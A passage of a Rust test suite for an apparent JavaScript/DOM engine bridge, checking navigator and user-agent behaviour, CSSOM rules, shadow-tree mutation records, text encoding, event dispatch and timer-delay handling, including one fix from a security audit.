        (r#""m":2,"d":["html","p","s"],"#, "CSS1Compat,html|p|s,10,0,0,0,true,html"),
    ] {
        let w = World::new();
        w.call("__lily_load", &page(more));
        w.call("__lily_run", "");
        assert_eq!(w.eval(asked), said, "{more}");
    }
}

/// What the engine's version starts with, and what its envelopes' engine field does.
#[cfg(not(any(feature = "bellard", feature = "v8")))]
const ENGINE: (&str, &[u8]) = ("0.18", b"0.18.0");
#[cfg(feature = "bellard")]
const ENGINE: (&str, &[u8]) = ("bellard 2026-06-04", b"b2026-");
#[cfg(feature = "v8")]
const ENGINE: (&str, &[u8]) = ("v8 ", b"");

#[test]
fn the_abi_is_versioned_and_the_dom_is_embedded() {
    assert_eq!(lfjs_abi_version(), LFJS_ABI_VERSION);
    let mut length = 0usize;
    let p = unsafe { lfjs_dom_source(&mut length) };
    assert!(!p.is_null() && length > 10_000);
    let version = unsafe { std::ffi::CStr::from_ptr(lfjs_engine_version()) };
    assert!(version.to_str().unwrap().starts_with(ENGINE.0), "{version:?}");
}

/// `LFJS_V8_FLAGS` reach V8 before it starts, for every world of the process. V8 reads its flags once a process, so this
/// test binary is run again for it: with `--expose-gc` among the flags its world has `gc`, without them none.
#[cfg(feature = "v8")]
#[test]
fn v8_flags_from_the_environment_reach_the_worlds() {
    const CHILD: &str = "LFJS_TEST_V8_FLAGS_CHILD";
    if std::env::var_os(CHILD).is_some() {
        println!("gc is {}", World::new().eval("typeof gc"));
        return;
    }
    let run = |flags: Option<&str>| {
        let mut c = std::process::Command::new(std::env::current_exe().unwrap());
        c.args(["--exact", "tests::v8_flags_from_the_environment_reach_the_worlds", "--nocapture", "--test-threads=1"]).env(CHILD, "1");
        match flags {
            Some(f) => c.env("LFJS_V8_FLAGS", f),
            None => c.env_remove("LFJS_V8_FLAGS"),
        };
        let out = c.output().unwrap();
        String::from_utf8_lossy(&out.stdout).into_owned() + &String::from_utf8_lossy(&out.stderr)
    };
    let with = run(Some("  --expose-gc\t--max-semi-space-size=1 "));
    assert!(with.contains("gc is function"), "with the flags: {with}");
    let without = run(None);
    assert!(without.contains("gc is undefined"), "without them: {without}");
}

#[test]
fn navigator_says_the_machine_the_bridge_runs_on() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    let (agent, platform) = (w.eval("navigator.userAgent"), w.eval("navigator.platform"));
    if cfg!(target_os = "macos") {
        // VS Code and other pages pick their fonts (-apple-system) and keys (Cmd) by it.
        assert!(agent.starts_with("Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36"), "{agent}");
        assert_eq!(platform, "MacIntel");
    } else {
        assert!(agent.starts_with("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"), "{agent}");
        assert_eq!(platform, "Win32");
    }
    // Everything past the first "/", as Blink's NavigatorID::appVersion (navigator_id.cc).
    assert_eq!(w.eval("navigator.appVersion"), agent.trim_start_matches("Mozilla/"));
}

/// The page's one-of-a-kind objects are ordinary ones of their interface, as Chromium's: a page may add to them. (They were
/// frozen: OneTrust's cookie dialog writes `navigator.sayswho`, reads it back undefined and stopped there, on speedtest.net
/// and every site that uses it.)
#[test]
fn a_page_may_add_to_navigator_and_its_siblings() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    assert_eq!(w.eval("navigator.sayswho = 'Chrome 152'; navigator.sayswho.split(' ')[1]"), "152");
    let shape = w.eval(
        "'use strict'; [navigator, navigator.clipboard, navigator.permissions, navigator.storage, navigator.userActivation, navigator.plugins, navigator.geolocation, screen,
          screen.orientation, performance, performance.timing, visualViewport]
          .map((o) => { o.mine = 1; const n = o.constructor.name; return [n, o instanceof window[n], Object.prototype.toString.call(o) === `[object ${n}]`, Object.keys(o).join()].join(); }).join(' ')",
    );
    let all = ["Navigator", "Clipboard", "Permissions", "StorageManager", "UserActivation", "PluginArray", "Geolocation", "Screen", "ScreenOrientation", "Performance", "PerformanceTiming", "VisualViewport"];
    assert_eq!(shape.replace("sayswho,mine", "mine"), all.map(|n| format!("{n},true,true,mine")).join(" "));
    // Attributes are the prototype's and read-only; methods may be replaced.
    assert_eq!(w.eval("navigator.userAgent = 'x'; [navigator.userAgent.startsWith('Mozilla/'), 'userAgent' in Navigator.prototype, navigator.hasOwnProperty('userAgent')].join()"), "true,true,false");
    assert_eq!(w.eval("(() => { try { return Navigator.prototype.userAgent; } catch (e) { return String(e); } })()"), "TypeError: Illegal invocation");
    assert_eq!(w.eval("(() => { try { return new Navigator(); } catch (e) { return String(e); } })()"), "TypeError: Illegal constructor");
    assert_eq!(w.eval("navigator.clipboard.writeText = () => 'mine'; navigator.clipboard.writeText('')"), "mine");
    assert_eq!(w.eval("[navigator.plugins.length, [...navigator.plugins].length, visualViewport.width > 0, visualViewport.scale, visualViewport.pageTop].join()"), "0,0,true,1,0");
    // The page's moments, in order, and its navigation's entry.
    assert_eq!(
        w.eval("(() => { const t = performance.timing, e = performance.getEntriesByType('navigation'); return [t.navigationStart <= t.domInteractive, t.domInteractive <= t.domContentLoadedEventEnd, t.domContentLoadedEventEnd <= t.loadEventEnd, e.length, e[0].type, e[0].duration === t.loadEventEnd - t.navigationStart].join(); })()"),
        "true,true,true,1,navigate,true",
    );
}

/// What Chromium's renderer always has and an app's start uses without asking: Lunar Client's React renderer called
/// navigator.mediaSession.setActionHandler while it rendered, read undefined, and its window showed its error page.
#[test]
fn navigator_has_the_media_session_gamepads_media_devices_and_notifications() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.eval("navigator.mediaSession.setActionHandler('nexttrack', () => {}); navigator.mediaSession.setActionHandler('seekto', null);");
    w.eval("navigator.mediaSession.metadata = new MediaMetadata({ title: 'Song', artist: 'Band', artwork: [{ src: 'a.png', sizes: '96x96' }] });");
    assert_eq!(w.eval("navigator.mediaSession.metadata.title + '|' + navigator.mediaSession.metadata.artist + '|' + navigator.mediaSession.metadata.artwork.length"), "Song|Band|1");
    assert_eq!(w.eval("navigator.mediaSession.playbackState"), "none");
    w.eval("navigator.mediaSession.playbackState = 'playing'; navigator.mediaSession.playbackState = 'bogus';");
    assert_eq!(w.eval("navigator.mediaSession.playbackState"), "playing");
    w.eval("navigator.mediaSession.setPositionState({ duration: 60, position: 5, playbackRate: 1 }); navigator.mediaSession.setPositionState();");
    assert_eq!(w.eval("try { navigator.mediaSession.setActionHandler('dance', () => {}); 'no' } catch (e) { e.constructor.name }"), "TypeError");
    assert_eq!(w.eval("try { navigator.mediaSession.metadata = {}; 'no' } catch (e) { e.constructor.name }"), "TypeError");
    assert_eq!(w.eval("String(navigator.mediaSession) + ' ' + typeof MediaSession"), "[object MediaSession] function");
    assert_eq!(w.eval("JSON.stringify(navigator.getGamepads())"), "[null,null,null,null]");
    assert_eq!(w.eval("typeof navigator.mediaDevices.enumerateDevices + ' ' + typeof navigator.mediaDevices.addEventListener"), "function function");
    w.eval("navigator.mediaDevices.enumerateDevices().then((d) => { globalThis.devices = d.length; }); navigator.mediaDevices.getUserMedia({ audio: true }).catch((e) => { globalThis.denied = e.name; });");
    w.eval("Notification.requestPermission().then((p) => { globalThis.permission = p; });");
    w.call("__lily_pump", "100");
    assert_eq!(w.eval("devices + ' ' + denied + ' ' + permission + ' ' + Notification.permission"), "0 NotFoundError denied denied");
}

/// The user's language as the host gives it (`language` in the first __lily_load), and Chromium's default without one.
#[test]
fn navigator_says_the_language_the_host_gives() {
    // (V8's default locale is the process's: said here in one of its own, away from the other tests' en-US.)
    if std::env::var_os("LFJS_TEST_ALONE").is_none() {
        let own = std::process::Command::new(std::env::current_exe().unwrap())
            .args(["--exact", "tests::navigator_says_the_language_the_host_gives"])
            .env("LFJS_TEST_ALONE", "1")
            .output()
            .unwrap();
        assert!(own.status.success(), "{}", String::from_utf8_lossy(&own.stdout));
        return;
    }
    let w = World::new();
    #[cfg(feature = "v8")]
    assert_eq!(w.eval("(1234.5).toLocaleString('en')"), "1,234.5");
    w.call("__lily_load", &PAGE.replacen('{', r#"{"language":"fr-FR","#, 1));
    #[cfg(feature = "v8")]
    assert_eq!(
        w.eval("[Intl.DateTimeFormat().resolvedOptions().locale, (1234.5).toLocaleString(), new Date(0).toLocaleDateString(undefined, { month: 'long', timeZone: 'UTC' })].join('|')"),
        "fr-FR|1\u{202f}234,5|janvier"
    );
    assert_eq!(w.eval("navigator.language + '|' + navigator.languages.join() + '|' + (navigator.languages === navigator.languages)"), "fr-FR|fr-FR,fr|true");
    let plain = World::new();
    plain.call("__lily_load", &PAGE.replacen('{', r#"{"language":"no such; tag","#, 1));
    assert_eq!(plain.eval("navigator.language + '|' + navigator.languages.join()"), "en-US|en-US,en");
}

/// A sheet's rules are of CSSOM's classes, which scripts ask for by name (Google's search page threw on CSSStyleRule).
#[test]
fn a_sheets_rules_are_of_their_own_classes() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.eval("globalThis.sheet = new CSSStyleSheet(); sheet.replaceSync(`.a, .b { width: 7px; .n { color: red } } @media (min-width: 1px) and print { .c { height: 1px } @supports (top: 0) { .d { top: 0 } } } @keyframes spin { from { top: 0 } 50% { top: 1px } to { top: 2px } } @font-face { font-family: X; src: url(x.woff2) } @layer base, page; @layer base { p { top: 0 } } @container card (width > 1px) { i { top: 0 } } @property --p { syntax: '<length>'; inherits: false; initial-value: 0px }`);");
    assert_eq!(
        w.eval("[...sheet.cssRules].map((r) => r.constructor.name + ':' + r.type).join()"),
        "CSSStyleRule:1,CSSMediaRule:4,CSSKeyframesRule:7,CSSFontFaceRule:5,CSSLayerStatementRule:0,CSSLayerBlockRule:0,CSSContainerRule:0,CSSPropertyRule:0"
    );
    assert_eq!(w.eval("const [a, m, k, f, l, b, c, p] = sheet.cssRules; globalThis.R = { a, m, k, f, l, b, c, p }; [a.selectorText, a.style.width, a.cssRules.length, a instanceof CSSGroupingRule, a instanceof CSSRule].join('|')"), ".a, .b|7px|1|true|true");
    assert_eq!(w.eval("[R.m.conditionText, R.m.media.mediaText, R.m.cssRules.length, R.m.cssRules[1].cssRules[0].selectorText, R.m.cssRules[0].parentRule === R.m, R.m.parentStyleSheet === sheet].join('|')"), "(min-width: 1px) and print|(min-width: 1px) and print|2|.d|true|true");
    assert_eq!(w.eval("[R.k.name, R.k.length, R.k.findRule('0%').keyText, R.k.cssRules[1].style.top].join('|')"), "spin|3|from|1px");
    assert_eq!(w.eval("[R.l.nameList.join('+'), R.b.name, R.c.containerName, R.c.containerQuery, R.p.name, R.p.syntax, R.p.inherits, R.p.initialValue].join('|')"), "base+page|base|card|(width > 1px)|--p|<length>|false|0px");
    assert_eq!(w.eval("sheet.insertRule('.z { top: 0 }', sheet.cssRules.length); sheet.cssRules.item(8).selectorText + sheet.cssRules.item(9) + Object.prototype.toString.call(sheet.cssRules)"), ".znull[object CSSRuleList]");
    assert_eq!(w.eval("try { new CSSStyleRule(); 'no' } catch (e) { e.message }"), "Illegal constructor");
}

/// A `<style>`'s sheet: its `cssRules` is one list, live, its rules those of the element's text as scripts change it by
/// either way (a library inserts a rule at each step of an animation, at `cssRules.length`).
#[test]
fn a_style_elements_rules_follow_its_text() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    w.eval("globalThis.style = document.createElement('style'); style.textContent = '/* a */ .a { top: 0 }\\n.b { top: 1px } .open {'; document.body.append(style); globalThis.sheet = style.sheet; globalThis.list = sheet.cssRules;");
    let names = "[...list].map((r) => r.selectorText).join()";
    assert_eq!(w.eval(&format!("{names} + '|' + (list === sheet.cssRules) + '|' + (list[0] === list[0]) + '|' + (list instanceof CSSRuleList)")), ".a,.b|true|true|true");
    assert_eq!(w.eval(&format!("globalThis.b = list[1]; sheet.insertRule('.c {{}}', list.length); sheet.insertRule('.d {{}}', list.length); sheet.insertRule('.z {{}}'); {names} + '|' + (list[2] === b)")), ".z,.a,.b,.c,.d|true");
    assert_eq!(w.eval("style.textContent"), ".z {}\n.a { top: 0 }\n.b { top: 1px }\n.c {}\n.d {}");
    assert_eq!(w.eval(&format!("sheet.deleteRule(1); {names} + '|' + (list[1] === b) + '|' + list[4] + '|' + (4 in list) + (3 in list) + '|' + Object.keys(list)")), ".z,.b,.c,.d|true|undefined|falsetrue|0,1,2,3");
    assert_eq!(w.eval(&format!("style.append('.e {{}}'); sheet.cssRules; {names}")), ".z,.b,.c,.d,.e");
    assert_eq!(w.eval(&format!("style.textContent = '.x {{}}'; sheet.insertRule('.y {{}}', 1); {names} + '|' + style.textContent")), ".x,.y|.x {}\n.y {}");
    assert_eq!(w.eval("try { sheet.insertRule('.y {}', 9); 'no' } catch (e) { e.name }"), "IndexSizeError");
    assert_eq!(w.eval("while (list.length) sheet.deleteRule(0); style.textContent + '|' + sheet.cssRules.length"), "|0");
}

/// A media element's text tracks: its <track>s' and those a script adds (svelte.dev reads textTracks[0].cues at once).
#[test]
fn a_media_element_lists_its_text_tracks() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.eval("const holder = document.createElement('div'); holder.innerHTML = '<video><track kind=captions srclang=en default><track label=two></video>'; globalThis.v = holder.firstChild;");
    assert_eq!(w.eval("[v.textTracks.length, v.textTracks[0].kind, v.textTracks[0].language, v.textTracks[0].mode, v.textTracks[0].cues.length, v.textTracks[1].kind, v.textTracks[1].label, v.textTracks[1].cues].join('|')"), "2|captions|en|showing|0|subtitles|two|");
    assert_eq!(w.eval("[v.querySelector('track').track === v.textTracks[0], v.textTracks === v.textTracks, [...v.textTracks].length, v.textTracks[2], v.querySelector('track').readyState].join('|')"), "true|true|2||0");
    assert_eq!(w.eval("const t = v.addTextTrack('metadata'); const b = new VTTCue(2, 3, 'b'), a = new VTTCue(1, 2, 'a'); t.addCue(b); t.addCue(a); [v.textTracks[2] === t, t.mode, [...t.cues].map((c) => c.text).join(), a.track === t, t.removeCue(a), t.cues.length].join('|')"), "true|hidden|a,b|true||1");
    assert_eq!(w.eval("v.textTracks.onaddtrack = () => {}; v.textTracks.addEventListener('change', () => { globalThis.heard = 1; }); v.textTracks.dispatchEvent(new Event('change')); heard + '|' + document.createElement('audio').textTracks.length"), "1|0");
}

/// The user agent the host gives a page (`userAgent` in its first __lily_load: an Electron app's webContents' user agent,
/// which Chromium's renderer takes at commit) is navigator's, appVersion's and its requests'; a later __lily_load, which a
/// page can make itself, keeps it; a page without one keeps the bridge's own.
#[test]
fn navigator_says_the_user_agent_the_host_gives() {
    let w = World::new();
    let page = PAGE.replacen('{', r#"{"userAgent":"Example/2.0 (Test) Thing/3","#, 1);
    w.call("__lily_load", &page);
    assert_eq!(w.eval("navigator.userAgent"), "Example/2.0 (Test) Thing/3");
    assert_eq!(w.eval("navigator.appVersion"), "2.0 (Test) Thing/3");
    assert_eq!(w.eval("clientInformation.userAgent"), "Example/2.0 (Test) Thing/3");
    w.call("__lily_load", &PAGE.replacen('{', r#"{"userAgent":"Other/1","#, 1));
    assert_eq!(w.eval("navigator.userAgent"), "Example/2.0 (Test) Thing/3", "a later load keeps the host's");
    let plain = World::new();
    plain.call("__lily_load", PAGE);
    assert!(plain.eval("navigator.userAgent").contains("LilyFrame/"), "a page without one keeps the bridge's own");
}

/// The user's own user agent for the process (`LILYFRAME_USER_AGENT`, which FrogLight's `--user-agent` sets, as Chromium's
/// `--user-agent` switch), trimmed, is navigator's and appVersion's when the host gives none for the page; the host's for a
/// page still comes first; unset or blank, the bridge says its own. The environment is the process's, so this test binary
/// is run again with it.
#[test]
fn navigator_says_the_users_own_user_agent() {
    const CHILD: &str = "LFJS_TEST_USER_AGENT_CHILD";
    if std::env::var_os(CHILD).is_some() {
        let w = World::new();
        w.call("__lily_load", PAGE);
        println!("plain={}|", w.eval("navigator.userAgent"));
        println!("version={}|", w.eval("navigator.appVersion"));
        let host = World::new();
        host.call("__lily_load", &PAGE.replacen('{', r#"{"userAgent":"Host/2.0","#, 1));
        println!("host={}|", host.eval("navigator.userAgent"));
        return;
    }
    let run = |agent: Option<&str>| {
        let mut c = std::process::Command::new(std::env::current_exe().unwrap());
        c.args(["--exact", "tests::navigator_says_the_users_own_user_agent", "--nocapture", "--test-threads=1"]).env(CHILD, "1");
        match agent {
            Some(a) => c.env("LILYFRAME_USER_AGENT", a),
            None => c.env_remove("LILYFRAME_USER_AGENT"),
        };
        let out = c.output().unwrap();
        String::from_utf8_lossy(&out.stdout).into_owned() + &String::from_utf8_lossy(&out.stderr)
    };
    let set = run(Some("  Mine/7.1 (Own) Thing/2 \t"));
    assert!(set.contains("plain=Mine/7.1 (Own) Thing/2|"), "the user's own, trimmed: {set}");
    assert!(set.contains("version=7.1 (Own) Thing/2|"), "{set}");
    assert!(set.contains("host=Host/2.0|"), "the host's for a page comes first: {set}");
    for (name, agent) in [("blank", Some("  ")), ("unset", None)] {
        let out = run(agent);
        assert!(out.contains("plain=Mozilla/5.0 (") && out.contains("LilyFrame/1.0 Safari/537.36|"), "{name}: the bridge's own: {out}");
    }
}

#[test]
fn scripts_run_in_order_each_seeing_the_elements_before_it_and_their_changes_come_back() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    assert_eq!(w.eval("String(early)"), "null");
    assert_eq!(w.eval("late.tagName"), "P");
    // Top-level declarations are shared between scripts, as in a browser; a script file comes from the host.
    assert_eq!(w.host.console, ["[\"log\",\"ready loading 2 loaded\"]"]);
    let changes = w.call("__lily_mutations", "");
    assert!(changes.starts_with("[{\"o\":\"text\",\"i\":5,\"t\":-"), "{changes}");
    assert!(changes.contains("\"x\":\"Clicks zero\""));
    assert_eq!(w.call("__lily_mutations", ""), "[]");
}

const SHADOW_PAGE: &str = r##"{"href":"file:///site/s.html","document":{"i":0,"t":"#document","c":[
 {"i":1,"t":"html","a":{},"c":[{"i":2,"t":"body","a":{},"c":[
  {"i":3,"t":"x-a","a":{"id":"a"},"c":[{"i":4,"t":"b","a":{"slot":"t"},"c":[]},{"i":5,"x":"text"}]},
  {"i":6,"t":"x-b","a":{"id":"b"},"c":[{"i":7,"t":"template","a":{"shadowrootmode":"open"},"c":[{"i":8,"t":"p","a":{},"c":[]},{"i":9,"t":"slot","a":{},"c":[]}]},{"i":10,"x":"light"}]},
  {"i":11,"t":"script","a":{},"r":"globalThis.seen = document.getElementById('b').shadowRoot?.innerHTML;"}
 ]}]}]}}"##;

/// A shadow tree reaches the host as what it shows: the slots with the host's children in them, each element with the
/// tree it is in (`"s"`), the host marked (`"h"`).
#[test]
fn a_shadow_tree_reaches_the_host_flat_with_its_slots_followed() {
    let w = World::new();
    w.call("__lily_load", SHADOW_PAGE);
    w.call("__lily_run", "");
    // Declared in the page: there for the scripts after it, and the host told once it is read.
    assert_eq!(w.eval("seen"), "<p></p><slot></slot>");
    let records = w.call("__lily_mutations", "");
    assert_eq!(
        records,
        r#"[{"o":"insert","p":2,"b":11,"n":{"i":6,"t":"x-b","a":{"id":"b"},"h":[],"c":[{"i":8,"t":"p","a":{},"s":6,"c":[]},{"i":9,"t":"slot","a":{},"s":6,"c":[{"i":10,"x":"light"}]}]}}]"#
    );
    // Attached by a script: the host's children go under its slots.
    w.eval("var a = document.getElementById('a'), r = a.attachShadow({ mode: 'open' }); 1");
    let records = w.call("__lily_mutations", "");
    assert_eq!(records, r#"[{"o":"remove","p":3,"i":4},{"o":"remove","p":3,"i":5},{"o":"shadow","i":3}]"#);
    w.eval("r.innerHTML = '<i><slot name=t>none</slot></i>'; 1");
    let records = w.call("__lily_mutations", "");
    assert!(records.contains(r#""t":"i","a":{},"s":3,"#), "{records}");
    assert!(records.contains(r#""t":"slot","a":{"name":"t"},"s":3,"c":[{"i":4,"t":"b","a":{"slot":"t"},"c":[]}]"#), "{records}");
    // The last child of a slot gone, the slot's own content is back; a child put in the host goes where it shows.
    w.eval("var b = a.querySelector('b'); b.remove(); 1");
    let records = w.call("__lily_mutations", "");
    assert!(records.contains(r#","i":4}"#) && records.contains(r#""x":"none""#), "{records}");
    w.eval("a.append(b); 1");
    let records = w.call("__lily_mutations", "");
    assert!(records.starts_with(r#"[{"o":"remove","#) && records.contains(r#""n":{"i":4,"t":"b""#), "{records}");
    // A child no slot shows is not the host's to see; one that takes a slot's name is.
    w.eval("var u = document.createElement('u'); a.append(u); 1");
    assert_eq!(w.call("__lily_mutations", ""), "[]");
    w.eval("u.slot = 't'; 1");
    let records = w.call("__lily_mutations", "");
    assert!(records.contains(r#""t":"slot""#) && records.contains(r#""t":"u""#), "{records}");
}

/// `adoptedStyleSheets`: each sheet's text sent once, each tree's list by the sheets' numbers, followed as they change.
#[test]
fn adopted_style_sheets_are_sent_once_and_followed() {
    let w = World::new();
    w.call("__lily_load", SHADOW_PAGE);
    w.call("__lily_run", "");
    w.call("__lily_mutations", "");
    w.eval("var s = new CSSStyleSheet(); s.replaceSync('p { color: red }'); var b = document.getElementById('b').shadowRoot; b.adoptedStyleSheets = [s]; 1");
    assert_eq!(w.call("__lily_mutations", ""), r#"[{"o":"sheet","i":1,"x":"p { color: red }"},{"o":"adopt","i":6,"l":[1]}]"#);
    w.eval("document.adoptedStyleSheets.push(s); 1");
    assert_eq!(w.call("__lily_mutations", ""), r#"[{"o":"adopt","l":[1]}]"#);
    w.eval("s.insertRule('i { color: blue }'); 1");
    assert_eq!(w.call("__lily_mutations", ""), r#"[{"o":"sheet","i":1,"x":"i { color: blue }\np { color: red }"}]"#);
    // A host made later says what its root adopted.
    w.eval("var c = document.createElement('x-c'); c.attachShadow({ mode: 'open' }).adoptedStyleSheets = [s]; document.body.append(c); 1");
    let records = w.call("__lily_mutations", "");
    assert!(records.contains(r#""t":"x-c","a":{},"h":[1]"#), "{records}");
    assert_eq!(w.eval("try { b.adoptedStyleSheets = [{}]; 'taken' } catch (e) { e.name + b.adoptedStyleSheets.length }"), "TypeError1");
    assert_eq!(w.eval("document.adoptedStyleSheets = []; b.adoptedStyleSheets.length + ':' + document.adoptedStyleSheets.length"), "1:0");
    assert_eq!(w.call("__lily_mutations", ""), r#"[{"o":"adopt","l":[]}]"#);
}

/// TextEncoder and TextDecoder give the web's UTF-8 whether the engine does it (V8's bridge) or the DOM's loops do: a
/// lone surrogate encoded as U+FFFD, each maximal invalid part decoded as one U+FFFD, a byte order mark dropped (kept with
/// ignoreBOM), a fatal decode throwing, a streamed one holding back a sequence cut in two.
#[test]
fn text_encoder_and_decoder_give_the_webs_utf8() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    let got = w.eval(
        r#"(() => {
            const hex = (u) => Array.from(u, (b) => b.toString(16).padStart(2, '0')).join('');
            const codes = (s) => Array.from(s, (c) => c.codePointAt(0).toString(16)).join(',');
            const d = new TextDecoder();
            const fatal = () => { try { new TextDecoder('utf-8', { fatal: true }).decode(new Uint8Array([0xff])); return 'none'; } catch (e) { return e.name; } };
            const streamed = new TextDecoder();
            return [
                hex(new TextEncoder().encode('aé€😀\ud800z')),
                codes(d.decode(new Uint8Array([0xef, 0xbb, 0xbf, 0x61, 0xc3, 0xa9, 0xe2, 0x82, 0xac, 0xf0, 0x9f, 0x98, 0x80]))),
                codes(new TextDecoder('utf-8', { ignoreBOM: true }).decode(new Uint8Array([0xef, 0xbb, 0xbf, 0x61]))),
                codes(d.decode(new Uint8Array([0x61, 0xe2, 0x82, 0x62, 0xff, 0xf0, 0x9f, 0x63, 0xed, 0xa0, 0x80]))),
                codes(d.decode(new Uint8Array(new Uint8Array([0x78, 0x61, 0x62, 0x79]).buffer, 1, 2))),
                fatal(),
                codes(streamed.decode(new Uint8Array([0xe2, 0x82]), { stream: true }) + streamed.decode(new Uint8Array([0xac]))),
            ].join('|');
        })()"#,
    );
    assert_eq!(got, "61c3a9e282acf09f9880efbfbd7a|61,e9,20ac,1f600|feff,61|61,fffd,62,fffd,fffd,63,fffd,fffd,fffd|61,62|TypeError|20ac");
}

#[test]
fn a_click_bubbles_through_capture_target_inline_handler_and_window() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    let prevented = w.call("__lily_event", r#"{"target":10,"type":"click","class":"mouse","init":{"clientX":5,"clientY":6}}"#);
    assert_eq!(prevented, "");
    assert_eq!(w.eval("log.join()"), "body,go 3,inline bold,window");
    w.eval("document.getElementById('go').onclick = e => e.preventDefault()");
    assert_eq!(w.call("__lily_event", r#"{"target":10,"type":"click","class":"mouse"}"#), "prevented");
}

#[test]
fn the_hosts_css_animation_and_transition_events_are_animation_and_transition_events() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    w.eval("var css = []; document.body.addEventListener('animationend', e => css.push([e.constructor.name, e.type, e.animationName, e.elapsedTime, e.bubbles, e.cancelable, e.composed].join()));
        document.body.addEventListener('transitionend', e => css.push([e.constructor.name, e.propertyName, e.elapsedTime, e.target.id, e.eventPhase].join()))");
    w.call("__lily_event", r#"{"target":10,"type":"animationend","class":"animation","cancelable":false,"init":{"animationName":"spin","elapsedTime":1.5,"pseudoElement":""}}"#);
    w.call("__lily_event", r#"{"target":10,"type":"transitionend","class":"transition","cancelable":false,"init":{"propertyName":"opacity","elapsedTime":0.2,"pseudoElement":""}}"#);
    assert_eq!(w.eval("css.join(' | ')"), "AnimationEvent,animationend,spin,1.5,true,false,false | TransitionEvent,opacity,0.2,bold,3");
}

#[test]
fn timers_run_on_the_hosts_clock_and_tree_changes_are_recorded() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    w.call("__lily_mutations", "");
    w.eval("var ticks = 0; var id = setInterval(() => { if (++ticks === 3) clearInterval(id); }, 10);
            setTimeout(() => { const li = document.createElement('li'); li.className = 'new'; li.textContent = 'Item';
                               document.body.appendChild(li); li.setAttribute('data-x', '1'); }, 25);
            requestAnimationFrame(t => console.log('frame at', t)); // 16 ms in, at the page's time of 17");
    assert_eq!(w.call("__lily_pump", "0"), "10");
    // The interval runs again 10 ms after it ran (at 16: 26); the timeout is due at 25.
    assert_eq!(w.call("__lily_pump", "16"), "25");
    // A late pump runs an interval once, then 10 ms later (no burst of the turns it missed).
    assert_eq!(w.call("__lily_pump", "100"), "110");
    assert_eq!(w.eval("ticks"), "2");
    assert_eq!(w.call("__lily_pump", "110"), "");
    assert_eq!(w.eval("ticks"), "3");
    assert!(w.host.console.iter().any(|m| m.contains("frame at 17")), "{:?}", w.host.console);
    let changes = w.call("__lily_mutations", "");
    assert!(changes.contains(r#"{"o":"insert","p":3,"b":null,"n":{"i":-"#), "{changes}");
    assert!(changes.contains(r#""t":"li","a":{"class":"new"},"c":[{"i":-"#), "{changes}");
    assert!(changes.contains(r#"{"o":"attr","i":-"#) && changes.contains(r#""n":"data-x","v":"1"}"#), "{changes}");
}

/// A pump looks for its due timers once (07-window.js, `listDue`), and runs them as if it looked before each: by their time,
/// those of one time in the order they were set; not one cleared meanwhile; one set by a timer at the next pump.
#[test]
fn due_timers_run_by_their_time_then_in_the_order_they_were_set() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    w.eval("var ran = []; const say = (what, ms, more) => setTimeout(() => { ran.push(what); if (more) more(); }, ms);
            say('c', 30); say('a', 10); say('c2', 30); say('b', 20, () => { clearTimeout(gone); say('late', 0); });
            say('a2', 10); const gone = say('gone', 25); say('d', 35); say('b2', 20); say('far', 5000);
            let turns = 0; const beat = setInterval(() => { ran.push('beat'); if (++turns === 2) clearInterval(beat); }, 15);");
    w.call("__lily_pump", "40");
    assert_eq!(w.eval("ran.join()"), "a,a2,beat,b,b2,c,c2,d");
    w.call("__lily_pump", "41");
    assert_eq!(w.eval("ran.join()"), "a,a2,beat,b,b2,c,c2,d,late");
    w.call("__lily_pump", "60");
    assert_eq!(w.eval("ran.join()"), "a,a2,beat,b,b2,c,c2,d,late,beat");
    // As many as a page may set at once, the furthest first.
    w.eval("ran = []; for (let i = 0; i < 300; i++) say(i, 300 - i);");
    w.call("__lily_pump", "400");
    assert_eq!(w.eval("ran.length + ' ' + ran.every((v, i) => v === 299 - i)"), "300 true");
}

/// H1 (the security audit of 2026-11-25): a timer's delay is HTML's `long`, as Edge 158 takes it (probed headless:
/// "1e300 inf -inf nan -1 max 2^53 2^31 3e9 at once, 2^32+5 at 5 ms, '7' at 7, 2^31-1 and 5e9 later, 1n a TypeError,
/// an interval of 1e300 one of 0, AbortSignal.timeout(2^32-1) waiting"). NaN, the infinities and a negative delay are
/// 0; a delay of 2^31 ms or more wraps (ToInt32). In an iframe's realm the same; the engine's own waits
/// (AbortSignal.timeout) at most 2^31 - 1 ms. What the host is told to wake for is never further: a delay of 1e300 was
/// handed to the hosts as it was, and they could make no time of it (the host's process aborted).
#[test]
fn a_timers_delay_is_a_long_as_edge_takes_it_and_never_more_than_the_host_can_wait() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    w.call("__lily_mutations", "");
    w.eval(
        "var fired = [];
         for (const [name, delay] of [['1e300', 1e300], ['inf', Infinity], ['-inf', -Infinity], ['nan', NaN], ['-1', -1],
                                      ['max', Number.MAX_VALUE], ['2^53', 2 ** 53], ['2^31', 2 ** 31], ['longest', 2 ** 31 - 1],
                                      ['2^32+5', 2 ** 32 + 5], ['text 7', '7'], ['3e9', 3e9], ['5e9', 5e9]])
           setTimeout(() => fired.push(name), delay);
         var ticks = 0; var every = setInterval(() => { if (++ticks === 2) clearInterval(every); }, 1e300);
         var signal = AbortSignal.timeout(2 ** 32 - 1);
         var big = (() => { try { setTimeout(() => {}, 1n); return 'no error'; } catch (e) { return e.constructor.name; } })();",
    );
    assert_eq!(w.call("__lily_next", ""), "0");
    assert_eq!(w.call("__lily_pump", "0"), "1", "the interval of 1e300 is one of 1 ms here, the next due then");
    assert_eq!(w.eval("fired.join()"), "1e300,inf,-inf,nan,-1,max,2^53,2^31,3e9");
